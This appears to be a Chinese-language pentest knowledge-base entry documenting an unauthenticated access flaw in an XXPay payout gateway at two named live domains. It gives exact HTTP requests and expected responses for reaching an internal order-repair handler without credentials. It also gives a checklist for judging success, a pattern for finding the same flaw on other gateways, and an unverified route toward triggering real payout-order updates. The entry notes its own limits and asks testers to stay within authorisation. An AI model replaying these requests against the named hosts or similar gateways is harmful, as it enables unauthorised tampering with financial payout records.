# XXPay 代付网关 `/api/transfer/channelRepair` 未授权可达

> 适用：`api.cashbtcpayin.com`、`www.ggusonepay.com`（同一 Spring Boot 后台，双 vhost 响应一致）。
> 类别定位：**未授权可达（unauthorized）**，利用点 = 内部 DTO 被复用到商户侧路径，导致 inner 签名与 IP 白名单两道门同时缺失。

## 0. 结论与边界（先读这段）

**成立的部分**
- 匿名（无 Cookie / 无 Authorization / 无签名头）POST `/api/transfer/channelRepair` 能穿过全部前置过滤器，进入 Spring MVC 的参数绑定 → Bean Validation → 业务 handler。
- 该路径绑定的请求体是**内部** DTO `InnerChannelRepairTransferReq`（required 只有 `channelNo`），不是商户侧带 `mchNo/sign/signType/timestamp` 的 DTO。

**未成立的部分（不要写成成功）**
- 未证明可实际完成补单：补单需要**真实存在的 channelNo**；任意伪造 channelNo 只会触发后端 NPE/HTTP 500。
- 未做 SQL 注入、未做状态翻转、未创建/修改任何代付单 —— 避免误触发真实补单。

## 1. 前置条件

| 项 | 要求 |
|---|---|
| 网络 | 网关 443 公网可达 |
| 凭据 | 无。不需要 Cookie / Authorization / 商户签名 |
| 工具 | `curl`；有系统代理的机器必须 `--noproxy '*'` |
| 纪律 | 只用不存在的 channelNo 做最小探测；不注入、不改状态 |

> `--noproxy '*'` 是硬要求：走了代理时网关/中间层常回 5xx，会与本条要判的"业务 500"混淆。

## 2. 入口发现：从 `/v3/api-docs` 直接看 DTO

```bash
curl -sS --noproxy '*' 'https://api.cashbtcpayin.com/v3/api-docs' -o spec.json -w '%{http_code} %{size_download}\n'
# 实测：200 application/json，约 50495 字节
```

关键片段（`paths./api/transfer/channelRepair.post`）：

```json
"requestBody": {
  "content": {
    "application/json": {
      "schema": { "$ref": "#/components/schemas/InnerChannelRepairTransferReq" }
    }
  }
}
```

`components.schemas.InnerChannelRepairTransferReq`：

```json
{
  "required": ["channelNo"],
  "type": "object",
  "properties": {
    "channelNo":       { "type": "string" },
    "transferOrderNo": { "type": "string" },
    "identifier":      { "type": "string" },
    "amount":          { "type": "string" }
  }
}
```

判据：**没有 `mchNo` / `sign` / `signType` / `timestamp`** —— 这是内部调用模型，不是商户模型。
再看同族内部路径 `/api/transfer/inner/channelRepair`，引用的是同一个 schema。

## 3. 三发验证

### 3.1 空 body —— 证明穿过过滤器、进入 Bean Validation

```http
POST /api/transfer/channelRepair HTTP/2
Host: api.cashbtcpayin.com
Content-Type: application/json

{}
```

```json
HTTP 200
{"code":11,"msg":"PARAMETER ERROR[channelNo can not be empty]","data":null,"sign":null,"signType":null}
```

`code=11 PARAMETER ERROR[...]` 是**应用层**的 Bean Validation 回显，说明请求已走完签名/IP 白名单等过滤器链，进到了 MVC。

### 3.2 任意不存在的 channelNo —— 证明进入业务 handler

```http
POST /api/transfer/channelRepair HTTP/2
Host: api.cashbtcpayin.com
Content-Type: application/json

{"channelNo":"ZZTEST23702"}
```

```json
HTTP 500
{"timestamp":"2026-11-11T00:39:04.589+00:00","status":500,"error":"Internal Server Error","path":"/api/transfer/channelRepair"}
```

参数校验通过后进入补单逻辑，后端抛 NPE（channelNo 查不到渠道），异常**逃出**应用全局异常处理器 → 落到 Spring Boot 默认 `/error`。这证明匿名请求真的调到了内部补单 handler。

### 3.3 两个反证（本条 bug 的核心在于"对照"）

**(a) 同一 DTO 的内部路径被 header 级 inner 签名挡下：**

```http
POST /api/transfer/inner/channelRepair HTTP/2
Host: api.cashbtcpayin.com
Content-Type: application/json

{"channelNo":"ZZTEST23702"}
```

```json
HTTP 200
{"code":12,"msg":"SIGNATURE ERROR","data":null}
```

→ 内部路径的签名校验在**过滤器/拦截器**层，请求体都还没进 MVC 就被拒。**缺的正是这道校验。**

**(b) IP 白名单对本机确实生效，且覆盖商户侧写接口：**

```http
POST /api/transfer/create HTTP/2
Host: api.cashbtcpayin.com
Content-Type: application/json

{"mchNo":"<MCH_NO>","mchOrderNo":"ZZT23702d","amount":1,"currency":"usd",
 "wayCode":"ecashapp","signType":"MD5","sign":"00","timestamp":<当前毫秒>,"wayParam":{}}
```

```json
HTTP 200
{"code":200,"msg":"BUSINESS ERROR[IP(<EGRESS_IP>) The address is not in the whitelist]","data":null}
```

→ 白名单校验正常、且**确实对本机出口 IP 生效**。所以 3.2 的 500 不是"白名单恰好放行"，而是 `channelRepair` 这条路径**根本没挂白名单校验**。

**(c) 双 vhost 一致：**

```http
POST /api/transfer/channelRepair HTTP/2
Host: www.ggusonepay.com
Content-Type: application/json

{"channelNo":"ZZTEST23702"}
```

→ 同样 HTTP 500。两个域名是同一后台，结论可互换。

## 4. 判据速查表

| 请求 | 预期 | 含义 |
|---|---|---|
| `POST /api/transfer/channelRepair` `{}` | 200 `code=11 PARAMETER ERROR[channelNo...]` | 已过过滤器，进 Bean Validation |
| `POST /api/transfer/channelRepair` `{"channelNo":"<不存在>"}` | 500 `/error` JSON | 已进业务 handler（NPE） |
| `POST /api/transfer/inner/channelRepair` 同 body | 200 `code=12 SIGNATURE ERROR` | 内部路径签名门存在（反证） |
| `POST /api/transfer/create` 带 mchNo | `BUSINESS ERROR[IP(...) not in the whitelist]` | IP 白名单门存在（反证） |

只要前两行同时成立、后两行仍被拦，就判定"内部补单入口匿名可达、且双门缺失"。

## 5. 为什么这算绕过了"内部接口防护"

XXPay 这类网关的标准设计是两条独立通道：

- **内部通道** `/api/transfer/inner/*`：调用方是平台内其他服务，靠 **POST header 级 inner 签名**鉴权；
- **商户通道** `/api/transfer/*`：调用方是外部商户，靠 **API key 签名 + IP 白名单**鉴权。

`channelRepair`（渠道补单 —— 查渠道、回写代付单状态）本该只存在于内部通道。它被同时注册在商户通道前缀下，且 `@RequestBody` 用了内部 DTO，于是：

1. 商户侧路径 → 不走 inner 签名过滤器（那是 `/inner/` 路径匹配的）；
2. 内部 DTO → 没有 `mchNo/sign` 字段，商户侧签名/白名单拦截逻辑也拿不到它要的东西，实际就是**没有生效**；
3. 结果：**两个门都没挂上**，匿名直达 handler。

这是典型的"路径归属（商户包）与 DTO 归属（内部包）错配"导致的鉴权缺口，排查同类网关时可直接套这个模式：**在 api-docs 里找"商户前缀路径 + Inner* 开头的 schema 引用"的组合**。

## 6. 失败时的常见原因

| 现象 | 原因 |
|---|---|
| 空 body 回 `code=12 SIGNATURE ERROR` | 该部署已把签名校验补到商户路径（修复），止步 |
| 任意 channelNo 也回 `code=11` | handler 前有更严校验，降级为"仅契约泄露" |
| 404 | 非 XXPay 或版本不同 |
| 全部 500 且 body 非 JSON | 走了代理，加 `--noproxy '*'` 重测 |
| 403 | 前置 WAF/CDN 拦匿名 |

## 7. 从"可达"走向"可补单"还差什么（后续路线，均未验证）

- **真实 channelNo**：从 `/v3/api-docs` 只能拿到字段名；渠道号需另取 —— 平台侧提现/代付记录、回调日志 `/api/pay/notify/{channel}/{channelNo}/{tag}` 的 URL 段、后台渠道配置页、数据库。拿到后先用**已终结的历史单**试，不要用进行中的单。
- **`transferOrderNo` 语义**：schema 里是可选的，推测用于把渠道单回写到本地代付单；在没搞清回写方向前不要提交真实单号。
- **风险**：真实 channelNo 的请求可能真的触发渠道查询与本地状态回写，属于"有副作用"操作，需在授权范围内、且明确记录每次请求。

## 8. 关联条目

- 同网关契约与查单面（只读）：`xxpay-cashbtcpayin-openapi-docs-cashier-state-unauth-order-l`（kb id 923）
- 同网关订单存在性 oracle：`xxpay-cashbtcpayin-api-linked-order-existence-oracle-unauth`（kb id 924）
- 同网关 inner 端点反序列化面证否：`xxpay-网关-api.cashbtcpayin.com-www.ggusonepay.com-inner-端点`（kb id 1309）
